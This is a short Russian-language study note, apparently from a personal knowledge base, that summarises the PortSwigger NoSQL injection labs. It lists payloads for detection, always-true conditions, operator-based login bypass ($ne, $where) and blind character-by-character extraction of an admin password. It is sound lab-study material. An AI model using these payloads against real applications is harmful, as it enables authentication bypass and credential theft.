---
tags: [portswigger, nosql]
status: reference
note: reference-разбор (не verified-live) — сверить на лабе
updated: 2026-10-27
---

# NoSQL injection — PortSwigger (все лабы)

> [!info] Связка: [[🧠 Methodology#🍃 NoSQL injection (Mongo/Couch/ES/Redis)|чеклист NoSQL]].

- **Detecting NoSQL injection** — в `category` добавить `'`, `"`, `\`, `;`, `{`, `}` → ошибка/изменение; затем `'||'1'=='1` (всегда-true) → показать скрытые товары.
- **Exploiting syntax injection** — `category=Gifts'+'` / булев тест `...' && 0 && 'x` vs `...' && 1 && 'x` → подтвердить инъекцию.
- **Operator injection (auth bypass)** — JSON-логин: `{"username":"admin","password":{"$ne":""}}` или `{"$where":"..."}`; urlencoded: `username[$ne]=x`.
- **Exploiting via `$where` / JS** — внедрить `' && this.password[0]=='a'||'` → blind посимвольно вытащить пароль админа.
- **Extracting data (`$regex`, blind)** — `admin' && this.password.match(/^a.*/)||'` → перебор символов по diff-ответу.
- **Timing-based** — `$where` с тяжёлым циклом → задержка подтверждает условие (осторожно — не DoS).

> [!tip] Пробовать смену Content-Type (form↔JSON), операторы в массивах/вложенных. Closure: bypass или извлечённые данные.
